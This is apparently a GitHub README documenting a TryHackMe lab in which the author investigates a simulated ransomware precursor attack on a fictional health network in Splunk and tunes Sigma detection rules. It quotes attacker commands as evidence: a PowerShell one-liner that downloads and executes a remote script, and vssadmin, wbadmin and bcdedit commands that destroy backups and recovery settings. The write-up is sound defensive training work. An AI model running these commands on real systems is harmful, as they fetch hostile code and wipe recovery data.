# 🛡️ Critical Condition – SOC Investigation & Detection Engineering

![TryHackMe](https://img.shields.io/badge/TryHackMe-Critical%20Condition-red?logo=tryhackme)
![SIEM](https://img.shields.io/badge/SIEM-Splunk-orange)
![Detection](https://img.shields.io/badge/Detection-Sigma-blue)
![Status](https://img.shields.io/badge/Project-In%20Progress-yellow)

## 📌 Project Overview

This project documents a practical SOC investigation conducted through the TryHackMe **Critical Condition** lab.

The scenario simulates a ransomware precursor attack against **Cedar Hollow Health Network (CHHN)**, attributed to the WARD SPIDER eCrime group.

The investigation focused on analyzing security events in Splunk Enterprise, reconstructing the attack chain, identifying detection gaps and improving Sigma rules through a Detection-as-Code (DaC) workflow.

The objective was to understand attacker behavior, investigate suspicious activity and develop more effective security detections.

---

## 🔎 Attack Chain Overview

The simulated attack involved the following stages:

1. 🌐 Initial Access – VPN appliance compromise.
2. 🔍 Discovery – Domain and infrastructure enumeration.
3. 🔑 Credential Access – DCSync activity.
4. 🖥️ Lateral Movement – SMBExec remote execution.
5. 🛑 Defense Evasion – Disabling system recovery.
6. 🚨 Mass Deployment Staging – Preparing remote service execution.

The ransomware payload was staged but was **not executed**.

---

## 1. 🌐 Initial Access – VPN Appliance (PR #1)

The investigation started with suspicious activity on `VPN-GW01`.

Using Splunk, I analyzed Sysmon Process Creation events (**Event ID 1**) and identified PowerShell execution spawned by:

`C:\Program Files\NetGate\NetGateWorker.exe`

The suspicious command contained:

- `-nop`: Runs PowerShell without loading the user profile.
- `-w hidden`: Executes with a hidden window.
- `-enc`: Uses an encoded PowerShell command.
- `Net.WebClient`: Retrieves content from a remote resource.

After decoding the Base64 command with CyberChef, I identified the following instruction:

`IEX (New-Object Net.WebClient).DownloadString('http://192.168.99.15/st2.ps1')`

This indicated that the VPN appliance worker process was launching PowerShell to download and execute a remote script.

I modified the Sigma detection rule to identify suspicious child processes spawned by the NetGate appliance.

**Validation results:**
- All four PR #1 pipeline checks passed.
- Environment Validation: 100%.
- True Positives: 3.
- False Positives: 0.
- Automated Red Team Tests: 3/3 bypass tests passed.

### 📸 Investigation Evidence

![VPN PowerShell Investigation](splunk-vpn-powershell.png)

![PR1 Validation](pr1-validation.png)

![PR1 Additional Validation Results](pr1-validation2.png)

---

## 2. 🔑 Credential Access – DCSync (PR #2)

The second investigation focused on suspicious Active Directory replication activity.

I analyzed Windows Security **Event ID 4662** on `DC-CHHN01` and identified the account:

`CHHN\svc_netgate`

The event contained the following indicators:

- Access Mask: `0x100`
- Object: `DC=chhn,DC=local`
- `DS-Replication-Get-Changes`
- `DS-Replication-Get-Changes-All`

These permissions are associated with Active Directory replication.

The presence of both replication rights was consistent with a **DCSync attack**, where an account abuses directory replication permissions to retrieve domain credential information.

I reviewed and modified the Sigma detection rule to identify suspicious replication activity while excluding specified legitimate service accounts.

**Validation results:**
- All four PR #2 pipeline checks passed.
- Environment Validation: 100%.
- True Positives: 1.
- False Positives: 0.
- Automated Red Team Tests: 3/3 bypass tests passed.
- Detection successfully merged.

### 📸 Investigation Evidence

![DCSync Security Event](splunk-dcsync-event.png)

![PR2 Detection Merged](pr2-merged.png)

![PR2 Additional Results](pr2-merged2.png)

---

## 3. 🖥️ Lateral Movement – SMBExec (PR #3)

The next investigation focused on lateral movement towards the backup infrastructure.

Using Splunk, I searched for Windows **Event ID 7045**, which records the installation of new services.

I identified a suspicious service on `BKP-CHHN01`:

| Field | Value |
|---|---|
| Computer | `BKP-CHHN01` |
| Service Name | `TVXR8F3K` |
| Service Account | `LocalSystem` |
| Event ID | `7045` |

The service command line contained several suspicious characteristics:

- `cmd.exe /Q /c` command execution.
- Reference to the `ADMIN$` administrative share.
- Creation of a temporary `execute.bat` script.
- Execution of the temporary script.
- Deletion of the script after execution.

These indicators were consistent with **Impacket-style SMBExec** remote service execution.

This investigation helped me understand how remote service creation can be abused for lateral movement and why Windows Service Control Manager events are valuable sources of detection telemetry.

I used these findings to develop and tune the Sigma detection rule in PR #3, focusing on service creation, command wrappers, administrative shares and temporary scripts.

**Current status:** Detection development and tuning in progress.

### 📸 Investigation & Detection Evidence

![SMBExec Investigation](splunk-smbexec-service.png)

![SMBExec Event Evidence](SMBexec.png)

![PR3 Detection Rule Commit](RULES-PR3-COMMIT.png)

![PR3 Approval Evidence](RULES-PR3-APPROVE.png)

---

## 4. 🛑 Defense Evasion – Inhibit System Recovery (PR #4)

According to the incident report, the attacker continued by disabling recovery mechanisms on the backup server.

The identified commands included:

- `vssadmin delete shadows /all /quiet`
- `wmic shadowcopy delete`
- `wbadmin delete catalog -quiet`
- `bcdedit /set {default} recoveryenabled no`
- `bcdedit /set {default} bootstatuspolicy ignoreallfailures`

These actions are associated with MITRE ATT&CK:

**T1490 – Inhibit System Recovery**

The objective of these commands is to interfere with recovery mechanisms and make it more difficult to restore systems after a ransomware attack.

This phase demonstrated why backup infrastructure is a critical target and why monitoring recovery-related commands is important in a SOC environment.

**Current status:** Detection development pending.

---

## 5. 🚨 Mass Deployment Staging (PR #5)

The final stage involved preparing remote service execution across multiple domain systems.

The incident report identified a suspicious service:

| Field | Value |
|---|---|
| Service Name | `svchost32` |
| Service Path | `C:\Windows\Temp\svchost.exe` |
| Event ID | `7045` |
| Account | `LocalSystem` |

The same service and payload path appeared across multiple hosts:

- `CHHN-PC03`
- `CHHN-PC11`
- `CHHN-PC27`
- `FS-EHR01`

The repeated service creation across multiple systems suggested automated deployment rather than isolated activity.

The attack was interrupted during the staging phase, before the ransomware payload was executed.

**Current status:** Detection development pending.

---

## 🧰 Tools & Technologies

| Category | Technology |
|---|---|
| SIEM | Splunk Enterprise |
| Query Language | SPL |
| Detection Rules | Sigma |
| Detection Engineering | Detection-as-Code |
| Threat Framework | MITRE ATT&CK |
| Log Sources | Windows Security Events, Sysmon |
| Investigation | Event Analysis, IOC Identification, Timeline Reconstruction |
| Validation | Sigma Checks, Environment Validation, Red Team Tests |
| Command Analysis | PowerShell, CyberChef |

---

## 🎯 Key Skills & Learning Outcomes

Through this lab, I gained practical experience in:

- 🔍 Investigating suspicious activity through Splunk searches.
- 📊 Analyzing Windows Event IDs 1, 4662 and 7045.
- 💻 Decoding and understanding suspicious PowerShell commands.
- 🔑 Identifying Active Directory DCSync behavior.
- 🖥️ Recognizing SMBExec remote service execution patterns.
- 🛠️ Developing and tuning Sigma detection rules.
- ⚖️ Understanding false positives and legitimate service account exclusions.
- 🎯 Mapping attacker behavior to MITRE ATT&CK.
- 🔄 Working with pull requests and automated Detection-as-Code pipelines.
- ✅ Understanding the importance of validating detections before deployment.

---

## 📈 Project Status

| Pull Request | Detection Area | Status |
|---|---|---|
| PR #1 | VPN Initial Access | ✅ Completed and validated |
| PR #2 | DCSync Credential Access | ✅ Completed, validated and merged |
| PR #3 | SMBExec Lateral Movement | 🔄 Detection development in progress |
| PR #4 | Inhibit System Recovery | ⏳ Pending |
| PR #5 | Mass Deployment Staging | ⏳ Pending |

**Overall project status: In Progress**

---

## 💡 Conclusion

This project provided practical experience in SOC investigation and Detection Engineering.

It demonstrated that effective security monitoring requires more than searching for isolated indicators. It requires understanding attacker techniques, correlating events across different systems and developing detection logic that can distinguish malicious behavior from legitimate activity.

The investigation also introduced me to a structured Detection-as-Code workflow, where Sigma rules are reviewed, tested and validated through automated pipelines before deployment.

The most valuable lesson was understanding how individual security events can be connected to reconstruct an attack chain and turn investigation findings into actionable detections.

---

## 🔗 Project Information

- **Platform:** TryHackMe
- **Lab:** Critical Condition
- **Focus:** SOC Analysis | Splunk | Detection Engineering | Sigma | Detection-as-Code
- **Repository:** [Critical Condition – Detection Engineering with Splunk](https://github.com/Samjex97/Critical-Condition-Detection-Engineering-with-Splunk)

---
